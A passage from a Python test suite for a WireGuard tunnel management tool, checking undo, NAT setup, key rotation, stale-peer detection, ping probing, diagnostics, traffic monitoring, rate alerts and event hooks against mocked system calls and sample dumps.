sysm.take()
rc, out, err = wg("undo", "wg0")
gone = wt.Conf.parse(read(path))
check("undo: the file is as it was before the last change, and the running tunnel with it",
      (0, False, True, True), (rc, any(p.name == "zed" for p in gone.peers), read(path + ".bak") == with_zed,
                               sysm.take()[0].startswith("wg syncconf wg0 ")))
rc, out, err = wg("undo", "wg0")
check("undo: again puts the change back", (0, with_zed), (rc, read(path)))
wg("undo", "wg0")
wg("set", "wg0", "--mtu", "1400")
rc, out, err = wg("undo", "wg0")
check("undo: says when what it put back needs a restart to take effect", True, "take effect at 'wgtraf restart wg0'" in out)
wg("peer", "set", "wg0", "bob", "--new-psk")
rc, out, err = wg("undo", "wg0")
check("undo: a change that retired a key cannot be undone, since the old file was not kept", (1, True),
      (rc, "nothing to undo" in err))
wg("peer", "set", "wg0", "bob", "--no-psk")
sysm.take()

# ------------------------------------------- NAT, new keys, stale peers

rc, out, err = wg("add", "wgn", "--address", "10.6.0.1/24,fd06::1/64", "--nat")
npath = os.path.join(D, "wgn.conf")
ntext = read(npath)
marked = [x for x in ntext.splitlines() if x.endswith("# wgtraf nat")]
check("add --nat: forwarding for both families, a table of the tunnel's own that masquerades, and its removal",
      (0, 3, True, True, True),
      (rc, len(marked), marked[0].startswith("PostUp = sysctl -q -w net.ipv4.ip_forward=1 net.ipv6.conf.all.forwarding=1"),
       "add chain inet wgtraf_wgn post { type nat hook postrouting priority 100; }; add rule inet wgtraf_wgn post "
       'iifname "%i" oifname != "%i" masquerade' in marked[1],
       marked[2].startswith("PostDown = nft delete table inet wgtraf_wgn")))
check("add --nat: those lines are wg-quick's alone, and the file still reads back the same",
      (False, ntext), ("PostUp" in wt.Conf.parse(ntext).stripped(), wt.Conf.parse(ntext).text()))
rc, out, err = wg("set", "wgn", "--nat", "off")
check("set --nat off: they go", (0, False), (rc, "wgtraf nat" in read(npath)))
wg("set", "wgn", "--nat", "on")
rc, out, err = wg("set", "wgn", "--nat", "on")
check("set --nat on: they come back, once", (3, "wgn: nothing to change"), (read(npath).count("# wgtraf nat"), out))
rc, out, err = wg("add", "w-n.1", "--address", "10.7.0.1/24", "--nat")
check("add --nat: the table's name is made of what nftables allows", True,
      bool(re.search(r"add table inet wgtraf_w_n_1_[0-9a-f]{4};", read(os.path.join(D, "w-n.1.conf")))))
dash, under = wt.Conf.parse("[Interface]\nAddress = 10.0.0.1/24\n"), wt.Conf.parse("[Interface]\nAddress = 10.0.0.1/24\n")
wt.set_nat(dash, "wg-a", True)
wt.set_nat(under, "wg_a", True)
tables = [re.search(r"add table inet (\w+);", c.text()).group(1) for c in (dash, under)]
check("add --nat: two tunnels whose names differ only in punctuation do not share a table",
      (True, "wgtraf_wg_a"), (tables[0] != tables[1], tables[1]))
real_which = wt.shutil.which
wt.shutil.which = lambda name: None
rc, out, err = wg("add", "wgm", "--address", "10.7.1.1/24", "--nat")
wt.shutil.which = real_which
check("add --nat: refused where there is no nft", (1, True, False),
      (rc, "needs nftables" in err, os.path.exists(os.path.join(D, "wgm.conf"))))
wg("remove", "wgn", "--purge")
wg("remove", "w-n.1", "--purge")

running(alice=(5 * MB, 5 * MB))
wg("due")
was = wt.Conf.parse(read(path)).find_peer("alice").get("PublicKey")
count_before = used()
sysm.take()
rc, out, err = wg("peer", "rekey", "wg0", "alice")
now_key = wt.Conf.parse(read(path)).find_peer("alice").get("PublicKey")
given = wt.Conf.parse(out[out.index("[Interface]"):])
check("peer rekey: a new key pair, the same addresses, and the configuration to hand over",
      (0, True, now_key, ["10.0.0.2/32", "fd00::2/128"], True),
      (rc, now_key != was, wt.public_of(given.interface.get("PrivateKey")), given.interface.values("Address"),
       sysm.take()[0].startswith("wg syncconf wg0 ")))
check("peer rekey: what the peer has used stays with it", (count_before, False),
      (used(), "wg0/" + was in wt.load_usage(D)))
rc, out, err = wg("rekey", "wg0")
SERVER_PUB = wt.public_of(wt.Conf.parse(read(path)).interface.get("PrivateKey"))
check("rekey: the tunnel's own key is new, and the peers to tell are named",
      (0, True, True, True), (rc, SERVER_PUB in out.splitlines(), SERVER_PUB != given.peers[0].get("PublicKey"),
                              "peers to update: alice, bob, branch" in out))
def long_ago(who, what, days):
    """Rewrite what wgtraf remembers of a peer, as if that many days had passed."""
    data = wt.load_usage(D)
    data["wg0/" + wt.Conf.parse(read(path)).find_peer(who).get("PublicKey")][what] = int(time.time()) - days * 86400
    write(os.path.join(D, ".wgtraf-usage.json"), json.dumps(data))


running(_hs=int(time.time()) - 100 * 86400, alice=(1, 2))
wg("due")
check("stale: the latest handshake ever seen is remembered, not just the tunnel's present one", True,
      time.time() - wt.load_usage(D)["wg0/" + now_key]["seen"] < 3600)
long_ago("alice", "seen", 100)
rc, out, err = wg("stale", "wg0")
check("stale: a peer whose last handshake is older than 90 days", (0, True, False),
      (rc, any(x.split()[:2] == ["wg0", "alice"] and x.split()[-1] in ("99", "100") for x in out.splitlines()),
       "bob" in out))
rc, out, err = wg("stale", "wg0", "--days", "200")
check("stale --days: none that long", (0, True), (rc, out.startswith("No peer has been away for 200 days")))
long_ago("bob", "since", 95)
rc, out, err = wg("stale", "--json")
check("stale: a peer that has never connected counts from when wgtraf first knew of it",
      [("alice", True), ("bob", False)], [(r["peer"], bool(r["last_handshake"])) for r in json.loads(out)])
running(bob=(1, 2))
rc, out, err = wg("stale", "wg0", "--suspend")
c = wt.Conf.parse(read(path))
check("stale --suspend: suspends the ones that have not been seen, not the one that is connected now",
      (0, True, False, True), (rc, c.find_peer("alice").suspended, c.find_peer("bob").suspended,
                               "alice on wg0 has not connected for 90 days, so suspended" in out))
wg("resume", "wg0", "alice")
running()
sysm.take()

# ---------------------------------------------------------- ping, doctor

check("format: milliseconds", ["0.4ms", "12ms", "250ms", "1.5s"], [wt.fmt_ms(x) for x in (0.0004, 0.012, 0.25, 1.5)])


class Sock:
    """An ICMP socket that goes nowhere: what was sent, and answers to hand back."""

    def __init__(self):
        self.out, self.inbox = [], []

    def sendto(self, packet, addr):
        self.out.append((packet, addr))

    def recvmsg(self, size, ancsize):
        if not self.inbox:
            raise BlockingIOError()
        return self.inbox.pop(0)

    def close(self):
        pass

    def answer(self, packet, at, raw=True, source=None):
        """The echo reply to PACKET, received at AT by the kernel's clock."""
        stamp = struct.pack("ll", int(at), int(round((at % 1) * 1e6)))
        reply = bytes([0 if packet[0] == 8 else 129]) + packet[1:]
        asked = [a for p, a in self.out if p == packet][0] if source is None else (source, 0)
        self.inbox.append(((b"\x45" + b"\0" * 19 if raw and packet[0] == 8 else b"") + reply,
                           [(socket.SOL_SOCKET, wt.SCM_TIMESTAMP, stamp)], 0, asked))


tick = [1000.0]
s4, s6 = Sock(), Sock()
pr = wt.Prober(opener=lambda v: (s4 if v == 4 else s6, True), clock=lambda: tick[0])
pr.WARM = 0.0
WHO = {"a": "10.0.0.2", "b": "10.0.0.3", "c": "fd00::4"}
pr.tick(WHO)
check("ping: one echo request to each address, with a good checksum, IPv6 on its own socket",
      ([("10.0.0.2", 0), ("10.0.0.3", 0)], [8, 8], [0, 0], [("fd00::4", 0)], 128),
      ([a for _, a in s4.out], [p[0] for p, _ in s4.out], [wt.icmp_checksum(p) for p, _ in s4.out],
       [a for _, a in s6.out], s6.out[0][0][0]))
s4.answer(s4.out[0][0], 1000.012)
s6.answer(s6.out[0][0], 1000.0305)
s4.inbox.append((b"\x45" + b"\0" * 19 + b"\0" * 8 + b"somebody else's echo", [], 0, ("10.0.0.9", 0)))
tick[0] = 1001.0
pr.tick(WHO)
check("ping: the round trip is timed by the kernel's receive time, not by when the answer is read",
      (12, 30, None, 0), (round(pr.stats["a"].rtt * 1000), round(pr.stats["c"].rtt * 1000),
                          pr.stats.get("b") and pr.stats["b"].rtt, pr.stats["a"].loss))
check("ping: how it is shown", ["12ms", "-", "..."], [wt.fmt_ping(pr.stats["a"]), wt.fmt_ping(None),
                                                        wt.fmt_ping(wt.Health())])
cold_sock = Sock()
cold = wt.Prober(opener=lambda v: (cold_sock, True), clock=lambda: tick[0])
cold.tick({"a": "10.0.0.2"})
cold_sock.answer(cold_sock.out[0][0], tick[0] + 0.9)        # stamped late: the kernel was not stamping yet
tick[0] += 1
cold.tick({"a": "10.0.0.2"})
first = (cold.stats["a"].ever, cold.stats["a"].rtt, wt.fmt_ping(cold.stats["a"]), cold.stats["a"].loss)
cold_sock.answer(cold_sock.out[1][0], tick[0] + 0.004)
tick[0] += 1
cold.tick({"a": "10.0.0.2"})
check("ping: an answer to an echo sent as the socket was opened is an answer, but its time is not believed",
      ((True, None, "ok", 0), "4ms"), (first, wt.fmt_ping(cold.stats["a"])))
late = Sock()
quick = wt.Prober(opener=lambda v: (late, True), clock=lambda: tick[0])
quick.WARM = 0.0
quick.tick({"a": "10.0.0.2"})
packet = late.out[0][0]
late.inbox.append((b"\x45" + b"\0" * 19 + bytes([0]) + packet[1:], [], 0, ("10.0.0.2", 0)))    # no receive time at all
tick[0] += 1
quick.tick({"a": "10.0.0.2"})
check("ping: without the kernel's receive time there is no round trip to report, only an answer",
      (True, None), (quick.stats["a"].ever, quick.stats["a"].rtt))
changes = []
for i in range(2, 9):
    tick[0] = 1000.0 + i
    changes += pr.tick(WHO)
check("ping: a peer that had answered and then misses five in a row is reported once; one that never "
      "answered is not", ([("a", "loss"), ("c", "loss")], "lost", True, False),
      (sorted(changes), wt.fmt_ping(pr.stats["b"]), pr.stats["a"].lost, pr.stats["b"].lost))
s4.answer([p for p, a in s4.out if a[0] == "10.0.0.2"][-1], tick[0] + 0.02)
tick[0] += 1
check("ping: and when it answers again", [("a", "reply")], pr.tick(WHO))
check("ping: the share lost of the last twenty", True, 60 <= pr.stats["a"].loss <= 80)
newest = {a[0]: p for p, a in s4.out}
s4.answer(newest["10.0.0.3"], tick[0] + 0.01, source="10.0.0.2")       # a's address answering for b
tick[0] += 1
pr.tick(WHO)
check("ping: an answer counts only when it comes from the address that was asked", (False, None),
      (pr.stats["b"].ever, pr.stats["b"].rtt))


def refuse(version):
    raise PermissionError(1, "Operation not permitted")


pr = wt.Prober(opener=refuse)
check("ping: not allowed to ping is said once, not fatal", ([], "ping: Operation not permitted"),
      (pr.tick(WHO), pr.error))
times = wt.ping("127.0.0.1", 2, 0.2) if os.name == "posix" and os.geteuid() == 0 else None
if times is not None:
    check("ping: this host answers on its own loopback, for real, in a time that is one", (2, True),
          (len(times), all(t is not None and 0 < t < 0.05 for t in times)))
else:
    print("skip  a real ping: needs root on a Unix, and the right to open a raw socket")

REAL_PING = wt.ping
answers = [[0.012, 0.015]]
wt.ping = lambda *a, **k: answers[0]
rc, out, err = wg("doctor", "nosuch")
check("doctor: an unknown tunnel", (1, True), (rc, "no tunnel nosuch" in err))
sysm.up.discard("wg0")
rc, out, err = wg("doctor", "wg0")
check("doctor: a tunnel that is down", (1, True, True), (rc, "FAIL  wg0 is down" in out, "1 thing to fix" in out))
sysm.up.add("wg0")
running(alice=(1000, 2000), bob=(10, 20))
rc, out, err = wg("doctor", "wg0", "alice")
check("doctor: a peer that works", (0, [True] * 5),
      (rc, [x in re.sub(r"handshake \ds ago", "handshake just now", out)
            for x in ("ok    wg0 is up, listening on UDP port 51900", "ok    alice: handshake just now from",
                      "ok    packets for 10.0.0.2 are routed into wg0", "ok    10.0.0.2 answers ping in 12ms",
                      "nothing found that would stop it working")]))
answers[0] = []
rc, out, err = wg("doctor", "wg0", "alice")
check("doctor: a recent handshake but no answer to ping is a warning, with both explanations",
      (0, True, True), (rc, "WARN  10.0.0.2 does not answer ping" in out, "as Windows does not by default" in out))
sysm.route_dev = "eth0"
rc, out, err = wg("doctor", "wg0", "alice")
check("doctor: a route that takes the peer's packets elsewhere", (1, True),
      (rc, "FAIL  packets for 10.0.0.2 leave by eth0, not wg0" in out))
sysm.route_dev = "wg0"
running(_hs=0, alice=(0, 148))
rc, out, err = wg("doctor", "wg0", "alice")
check("doctor: a peer that never connected, and what to check on its side", (1, [True] * 5),
      (rc, [x in out for x in ("FAIL  alice has never completed a handshake",
                               "Endpoint must be vpn.example.com:51900", "must be " + SERVER_PUB,
                               "this side has none", "has sent 148 B to it and heard nothing back")]))
running(_hs=int(time.time()) - 4000, alice=(1000, 2000))
rc, out, err = wg("doctor", "wg0", "alice")
check("doctor: an old handshake is normal for a quiet peer", (0, True, True),
      (rc, "note  alice: last handshake 1h 06m ago" in out, "PersistentKeepalive = 25 on its side" in out))
running(_hs=int(time.time()) - 4000, _ka="25", alice=(1000, 2000))
rc, out, err = wg("doctor", "wg0", "alice")
check("doctor: but not for one this side sends keepalives to", (1, True),
      (rc, "although this side sends it a keepalive every 25 seconds" in out))
running(bob=(10, 20))
rc, out, err = wg("doctor", "wg0", "alice")
check("doctor: a peer in the file that the running tunnel does not have", (1, True, True),
      (rc, "FAIL  alice is in the file but not in the running tunnel" in out, "'wgtraf apply wg0'" in out))
rc, out, err = wg("doctor", "wg0")
check("doctor: the tunnel as a whole", (0, True, True),
      (rc, "peers: 2 not in the running tunnel, 1 up" in out, "WARN  alice is in the file" in out))
sysm.take()
rc, out, err = wg("apply", "wg0")
check("apply: the running tunnel is brought in line with the file", (0, "wg0 now runs what its file says", True),
      (rc, out, sysm.take()[0].startswith("wg syncconf wg0 ")))
wg("suspend", "wg0", "alice", "--for", "2h")
rc, out, err = wg("doctor", "wg0", "alice")
check("doctor: a suspended peer", (1, True), (rc, "FAIL  alice is suspended: until " in out))
wg("resume", "wg0", "alice")
sysm.clock = "no"
rc, out, err = wg("doctor", "wg0")
check("doctor: a clock that is not synchronised", True, "WARN  this host's clock is not synchronised" in out)
sysm.clock = "yes"
wg("suspend", "wg0")
rc, out, err = wg("doctor", "wg0", "alice")
check("doctor: a suspended tunnel", (1, True), (rc, "FAIL  wg0 is suspended" in out))
wg("resume", "wg0")
wt.ping = REAL_PING
running()
sysm.take()

# ------------------------------------------------------------------ monitor

M = os.path.join(TMP, "mon")
os.mkdir(M)
E = base64.b64encode(b"\xcf" * 32).decode()     # a peer with no name: shown by its key, "z8/Pz8/Pz8"
DV = wt.public_of(wt.gen_private())
write(os.path.join(M, "wg0.conf"), """[Interface]
PrivateKey = %s
Address = 10.8.0.1/24
ListenPort = 51820

[Peer]
# Name = alice
PublicKey = %s
AllowedIPs = 10.8.0.2/32

[Peer]
# Name = bob
PublicKey = %s
AllowedIPs = 10.8.0.3/32
PersistentKeepalive = 25

#suspended# [Peer]
#suspended# # Name = carol
#suspended# PublicKey = %s
#suspended# AllowedIPs = 10.8.0.4/32
""" % (SRV, PA, PB, PC))
write(os.path.join(M, "wg1.conf"), """[Interface]
# Suspended = yes
PrivateKey = %s
Address = 10.9.0.1/24
ListenPort = 51821

[Peer]
# Name = dave
PublicKey = %s
AllowedIPs = 10.9.0.2/32
""" % (SRV, DV))
T0 = 1765880000
SPUB = wt.public_of(SRV)


def iface(name="wg0", port=51820):
    return "\t".join([name, SRV, SPUB, str(port), "off"])


def peer(key, ep, allowed, hs, rx, tx, ka="off", psk="(none)", name="wg0"):
    return "\t".join([name, key, psk, ep, allowed, str(hs), str(rx), str(tx), ka])


def frame(*lines):
    return "\n".join(lines) + "\n"


F = [
    frame(iface(), peer(PA, "198.51.100.7:40000", "10.8.0.2/32", T0 - 10, 1000, 2000),
          peer(PB, "203.0.113.9:51820", "10.8.0.3/32", T0 - 400, 500, 500, "25", "c2VjcmV0"),
          peer(E, "(none)", "10.8.0.9/32", 0, 0, 0)),
    frame(iface(), peer(PA, "198.51.100.7:40000", "10.8.0.2/32", T0 - 10, 126000, 252000),
          peer(PB, "203.0.113.9:51820", "10.8.0.3/32", T0 - 400, 500, 500, "25", "c2VjcmV0"),
          peer(E, "(none)", "10.8.0.9/32", 0, 0, 0)),
    frame(iface(), peer(PA, "198.51.100.99:41000", "10.8.0.2/32", T0 + 2, 126000, 252000),
          peer(PB, "203.0.113.9:51820", "10.8.0.3/32", T0 + 2, 1500, 500, "25", "c2VjcmV0"),
          peer(E, "(none)", "10.8.0.9/32", 0, 0, 0)),
]
REPLAY = os.path.join(TMP, "replay.txt")
write(REPLAY, "".join("@ %d\n%s" % (T0 + i, f) for i, f in enumerate(F)))
parsed = wt.parse_dump(F[0])
check("dump: tunnels and peers are read, and the private and preshared keys are not kept",
      (["wg0"], 51820, 3, False, True),
      (sorted(parsed), parsed["wg0"]["port"], len(parsed["wg0"]["peers"]),
       SRV in repr(parsed) or "c2VjcmV0" in repr(parsed), parsed["wg0"]["peers"][1]["psk"]))
check("dump: '(none)' and 'off' become empty", ("", 0, 25),
      (parsed["wg0"]["peers"][2]["endpoint"], parsed["wg0"]["peers"][0]["keepalive"],
       parsed["wg0"]["peers"][1]["keepalive"]))
cache = wt.ConfCache(M)
mon = wt.Monitor()
mon.update(wt.parse_dump(F[0]), cache.load(), T0)
wg0 = mon.tunnels["wg0"]
al, bo, ca, un = (wg0.peers[k] for k in (PA, PB, PC, E))
check("monitor: the first sample sets the baseline: states, names, no rates, no events",
      (["up", "down", "susp", "never", "off"], ["alice", "bob", "carol", E[:10], "dave"], 0.0, 0),
      ([al.state, bo.state, ca.state, un.state, mon.tunnels["wg1"].peers[DV].state],
       [al.label, bo.label, ca.label, un.label, mon.tunnels["wg1"].peers[DV].label], mon.rx_rate,
       len(mon.events)))
check("monitor: tunnels are up, down or suspended", ["up", "suspended"],
      [t.state for t in mon.tunnel_list()])
mon.update(wt.parse_dump(F[1]), cache.load(), T0 + 1)
check("monitor: rates are the change in the counters over the time between samples",
      (125000.0, 250000.0, 125000.0, 250000.0, 125000, 250000),
      (al.rx_rate, al.tx_rate, mon.rx_rate, wg0.tx_rate, al.srx, mon.stx))
check("monitor: nothing happened, so no events", 0, len(mon.events))
mon.update(wt.parse_dump(F[2]), cache.load(), T0 + 2)
check("monitor: a new handshake while up is a rekey, a moved endpoint is roaming, the first "
      "handshake after silence is up",
      [("alice", "rekey"), ("alice", "roam"), ("bob", "up")], [(e[2], e[3]) for e in mon.events])
check("monitor: the peak is kept and the session average follows", (125000.0, 250000.0, 1000.0),
      (mon.peak_rx, mon.peak_tx, bo.rx_rate))
check("monitor: top users by traffic this session", ["alice", "bob"],
      [p.label for p in mon.peers("session")][:2])
check("monitor: by name, filtered", ["bob"], [p.label for p in mon.peers("name", "203.0.113")])
mon.events.clear()
mon.update(wt.parse_dump(F[2]), cache.load(), T0 + 200)
check("monitor: three minutes without a handshake: idle, or down when keepalives are sent",
      [("alice", "idle"), ("bob", "down")], [(e[2], e[3]) for e in mon.events])
mon.events.clear()
reset = frame(iface(), peer(PA, "198.51.100.99:41000", "10.8.0.2/32", T0 + 2, 10, 20),
              peer(PB, "203.0.113.9:51820", "10.8.0.3/32", T0 + 2, 1500, 500, "25"))
mon.update(wt.parse_dump(reset), cache.load(), T0 + 201)
check("monitor: counters that went backwards are a restart, not traffic", (0.0, 126000 - 1000, 10),
      (al.rx_rate, al.srx, al.rx))
check("monitor: a peer that is in no file and left the tunnel is removed",
      ([(E[:10], "removed")], False), ([(e[2], e[3]) for e in mon.events], E in wg0.peers))
mon.events.clear()
mon.update({}, cache.load(), T0 + 202)
check("monitor: the tunnel going down is one event, and its peers are off",
      ([("", "tun-dn")], "down", "off", 0.0), ([(e[2], e[3]) for e in mon.events], wg0.state, al.state,
                                              mon.rx_rate))
mon.events.clear()
mon.update(wt.parse_dump(reset), cache.load(), T0 + 203)
check("monitor: and coming back is one event, not one per peer", [("", "tun-up")],
      [(e[2], e[3]) for e in mon.events])
mon.events.clear()
confs = cache.load()
held = confs["wg0"].copy()
held.find_peer("alice").suspended = True
gone = frame(iface(), peer(PB, "203.0.113.9:51820", "10.8.0.3/32", T0 + 2, 1500, 500, "25"))
mon.update(wt.parse_dump(gone), dict(confs, wg0=held), T0 + 204)
check("monitor: a peer suspended in the file and out of the tunnel is shown as suspended",
      ([("alice", "susp")], "susp"), ([(e[2], e[3]) for e in mon.events], al.state))
mon.events.clear()
mon.update(wt.parse_dump(reset), confs, T0 + 205)
check("monitor: and resumed", ([("alice", "resume")], True), ([(e[2], e[3]) for e in mon.events], al.live))
soon = confs["wg0"].copy()
soon.find_peer("alice").cset("Expires", wt.iso(T0 + 86400 + 206))
mon.update(wt.parse_dump(reset), dict(confs, wg0=soon), T0 + 206)
shown = "".join(wt.detail_lines(al, T0 + 206, 78, 20))
check("monitor: a peer's expiry date is shown in its detail", (T0 + 86400 + 206.0, True),
      (al.expires, "Expires" in shown and "(in 1d 00h)" in shown))
late = soon.copy()
late.find_peer("alice").cset("Expires", wt.iso(T0))
late.find_peer("alice").suspended = True
mon.events.clear()
mon.update(wt.parse_dump(gone), dict(confs, wg0=late), T0 + 207)
check("monitor: a peer suspended because it expired says so",
      (True, True), (mon.events[-1][4].startswith("suspended: expired "),
                     "Suspended         expired " in "".join(wt.detail_lines(al, T0 + 207, 78, 20))))
mon.update(wt.parse_dump(reset), confs, T0 + 208)
paid = confs["wg0"].copy()
paid.find_peer("alice").cset("Quota", "1G/month")
paid.find_peer("alice").cset("Limit", "20M/5M")
mon.update(wt.parse_dump(reset), dict(confs, wg0=paid), T0 + 209, {"wg0/" + PA: {"used": 256 * 2 ** 20}})
shown = "".join(wt.detail_lines(al, T0 + 209, 78, 22))
check("monitor: a peer's quota, what it has used of it, and its rate limit are in its detail",
      (True, True), ("Quota             256 MiB of 1.00 GiB used this month (25%)" in shown,
                     "Rate limit        20Mbit/s to it, 5Mbit/s from it" in shown))
head, rows = wt.user_table(mon.peers("session"), 158)
check("screens: a wide traffic page has columns for them",
      (True, ["256", "MiB", "25%", "20M/5M"]), (all(x in head for x in ("Used", "Quota", "Limit")),
                                                [r for r, _ in rows if " alice " in r][0].split()[-4:]))
for i, used_now in enumerate((700, 850, 990, 1100)):
    mon.update(wt.parse_dump(reset), dict(confs, wg0=paid), T0 + 209.1 + i / 10, {"wg0/" + PA: {"used": used_now * 2 ** 20}})
check("monitor: passing 80%, 95% and 100% of a quota are events",
      ["has used 83% of its quota (850 MiB of 1.00 GiB this month)", "has used 96% of its quota (990 MiB of 1.00 GiB this month)",
       "has used 107% of its quota (1.07 GiB of 1.00 GiB this month): over it"],
      [e[4] for e in mon.events if e[3] == "quota"])
heldc = paid.copy()
heldc.find_peer("alice").cset("Held", "throttle")
mon.update(wt.parse_dump(reset), dict(confs, wg0=heldc), T0 + 209.6, {"wg0/" + PA: {"used": 1100 * 2 ** 20}})
shown = "".join(wt.detail_lines(al, T0 + 209.6, 100, 22))
check("monitor: a peer held for its quota shows the rate it is held to", ("1M/1M", True, True),
      (al.limit, "over it, so held to the rate below" in shown, "Rate limit        1Mbit/s to it, 1Mbit/s from it" in shown))
mon.update(wt.parse_dump(reset), confs, T0 + 210)
tick[0] = float(T0 + 211)
s4 = Sock()
mon.prober = wt.Prober(opener=lambda v: (s4, True), clock=lambda: tick[0])
mon.prober.WARM = 0.0
awake = frame(iface(), peer(PA, "198.51.100.99:41000", "10.8.0.2/32", T0 + 200, 10, 20),
              peer(PB, "203.0.113.9:51820", "10.8.0.3/32", T0 + 2, 1500, 500, "25"))
mon.update(wt.parse_dump(awake), confs, T0 + 211)
s4.answer(s4.out[0][0], T0 + 211.012)
tick[0] += 1
mon.update(wt.parse_dump(awake), confs, T0 + 212)
check("monitor: only the peers that are up are pinged (a ping would wake a quiet tunnel)",
      ([("10.8.0.2", 0)], "12ms", None), (sorted(set(a for _, a in s4.out)), wt.fmt_ping(al.health), bo.health))
head, rows = wt.peer_table(mon.peers(), T0 + 212, 78, True)
check("screens: with ping on, the peer table has a Ping column, still within 80 columns",
      (True, {78}, "12ms"), ("Ping" in head.split(), {len(head)} | {len(r) for r, _ in rows},
                             [r for r, _ in rows if " alice " in r][0].split()[-1]))
check("monitor: the detail says how a peer answers ping", True,
      "Ping              12ms now, 12ms on average, 0% of the last 1 lost" in "".join(wt.detail_lines(al, T0 + 212, 78, 22)))
mon.set_probe(False)
mon.update(wt.parse_dump(reset), confs, T0 + 213)
check("monitor: and with ping off, nothing is kept", (None, None), (mon.prober, al.health))
only = wt.Monitor("wg1")
only.update(wt.parse_dump(F[0]), cache.load(), T0)
check("monitor -i: only the tunnel asked for", ["wg1"], sorted(only.tunnels))
check("monitor: as JSON", (["wg0", "wg1"], "alice"),
      ([t["name"] for t in mon.as_dict()["tunnels"]], mon.as_dict()["tunnels"][0]["peers"][0]["name"]))
mon.reset()
check("monitor: reset clears the session figures, not the tunnels' own counters", (0, 0, 0.0, 10),
      (mon.srx, al.srx, mon.peak_rx, al.rx))

# -------------------------------------------------------------------- alerts

check("alert rate: bits a second and the seconds it must last",
      [(6250000.0, 10.0), (62500.0, 30.0), (125000000.0, 5.0)],
      [wt.parse_rate(x) for x in ("50M", "500k:30", "1Gbit/s:5")])
check("alert rate: a capital B is bytes a second", [(5000000.0, 30.0), (1250000.0, 10.0), (500000.0, 10.0)],
      [wt.parse_rate(x) for x in ("5MB:30", "10Mb", "500kB/s")])
for bad in ("fast", "0", "50X", ""):
    try:
        got = wt.parse_rate(bad)
    except wt.Fail:
        got = "refused"
    check("alert rate: %r is refused" % bad, "refused", got)


def busy(rx, key=PA):
    return wt.parse_dump(frame(iface(), peer(key, "198.51.100.7:40000", "10.8.0.2/32", T0 - 10, rx, 0)))


mon = wt.Monitor()
mon.limit = (100000, 2)             # 800 kb/s for two seconds
for i, rx in enumerate((0, 125000, 250000, 375000, 500000, 500000, 500000)):
    mon.update(busy(rx), cache.load(), T0 + i)
check("alert rate: an event once a peer has stayed above it long enough, and one when it ends",
      [(T0 + 3, "alice", "rate", "at 1.0 Mb/s, above 800.0 kb/s for 2s"),
       (T0 + 5, "alice", "rate-ok", "back under 800.0 kb/s")],
      [(e[0], e[2], e[3], e[4]) for e in mon.events])
check("events: each carries the peer's public key, and is handed out once", ([PA, PA], []),
      ([e[5] for e in mon.take()], mon.take()))
mon = wt.Monitor()
mon.limit = (100000, 2)
for i, rx in enumerate((0, 125000, 250000, 250000, 375000, 500000)):
    mon.update(busy(rx), cache.load(), T0 + i)
check("alert rate: a burst shorter than that is not reported", [], list(mon.events))


class Log:
    LOG_WARNING, LOG_NOTICE = 4, 5

    def __init__(self):
        self.lines = []

    def syslog(self, priority, text):
        self.lines.append((priority, text))


EVS = [(T0, "wg0", "bob", "down", "no handshake for 3m 20s", PB),
       (T0 + 1, "wg0", "alice", "rekey", "new handshake", PA),
       (T0 + 2, "wg0", "", "tun-up", "tunnel is up", "")]
n = wt.Notifier()
n.log = Log()
n.handle(EVS)
check("syslog: trouble is a warning, the rest a notice, and routine rekeys are left out",
      [(4, "wg0 bob down: no handshake for 3m 20s"), (5, "wg0 tun-up: tunnel is up")], n.log.lines)
HOOK = os.path.join(TMP, "hook.py")
HOOKED = os.path.join(TMP, "hooked")
os.mkdir(HOOKED)
write(HOOK, "import os, sys\ne = os.environ\n"
            "with open(os.path.join(sys.argv[1], e['WGTRAF_TIME'] + e['WGTRAF_EVENT']), 'w') as f:\n"
            "    f.write('|'.join(e['WGTRAF_' + k] for k in ('EVENT', 'TUNNEL', 'PEER', 'KEY', 'TEXT', 'TIME')))\n")


def hooked():
    """What the hook was told, one line per run, oldest event first; and forget it."""
    out = []
    for name in sorted(os.listdir(HOOKED)):
        out.append(read(os.path.join(HOOKED, name)))
        os.unlink(os.path.join(HOOKED, name))
    return out


q = shlex.quote
PY = sys.executable.replace("\\", "/")
HOOK_CMD = "%s %s %s" % (q(PY), q(HOOK.replace("\\", "/")), q(HOOKED.replace("\\", "/")))
n = wt.Notifier(HOOK_CMD, kinds=wt.EVENT_KINDS)
n.handle(EVS)
n.close()
check("hook: the command runs once per event with the details in its environment",
      ["down|wg0|bob|%s|no handshake for 3m 20s|%d" % (PB, T0), "rekey|wg0|alice|%s|new handshake|%d" % (PA, T0 + 1),
       "tun-up|wg0|||tunnel is up|%d" % (T0 + 2)], hooked())
check("hook: all ran and none failed", (3, 0, 0), (n.started, n.failed, n.dropped))
n = wt.Notifier("%s -c %s" % (q(PY), q("import time; time.sleep(30)")), kinds=wt.EVENT_KINDS)
n.handle([EVS[0]] * 250)
check("hook: at most four at once, a bounded queue, the rest dropped and counted", (4, 196, 50),
      (len(n.running), len(n.queue), n.dropped))
n.queue.clear()
n.TIMEOUT = 0.2
time.sleep(0.4)
n.tick()
check("hook: a command that runs too long is killed and counted as failed", (0, 4), (len(n.running), n.failed))
n = wt.Notifier("/nonexistent/wgtraf-hook")
n.handle([EVS[0]])
check("hook: a command that cannot be started is counted, not fatal", (1, 0), (n.failed, len(n.running)))
check("notify: the default leaves out the routine events; 'all' and lists are accepted",
      (False, True, ("up", "down")), ("rekey" in wt.parse_kinds(None), "rekey" in wt.parse_kinds("all"),
                                      wt.parse_kinds("up, down")))
rc, out, err = wg("watch", "--replay", REPLAY, "--dir", M)
check("watch: one line per event", (0, ["wg0 alice rekey new handshake",
                                        "wg0 alice roam 198.51.100.7:40000 -> 198.51.100.99:41000",
                                        "wg0 bob up handshake from 203.0.113.9:51820"]),
      (rc, [x.split(" ", 2)[2] for x in out.splitlines()]))
rc, out, err = wg("watch", "--replay", REPLAY, "--dir", M, "--quiet", "--on-event", HOOK_CMD)
check("watch --quiet --on-event: nothing printed, the command told of what matters",
      (0, "", ["roam", "up"]), (rc, out, sorted(x.split("|")[0] for x in hooked())))
rc, out, err = wg("watch", "--replay", REPLAY, "--dir", M, "--on-event", HOOK_CMD, "--notify", "nonsense")
check("watch --notify: an unknown event is refused", (1, True), (rc, "is not an event" in err))
rc, out, err = wg("watch", "--replay", REPLAY, "--dir", M, "--notify", "up")
check("watch --notify: needs somewhere to send them", (1, True), (rc, "needs --on-event or --syslog" in err))
rc, out, err = wg("watch", "--replay", REPLAY, "--dir", M, "--alert-rate", "quick")
check("watch --alert-rate: a bad rate is refused", (1, True), (rc, "is not a rate" in err))

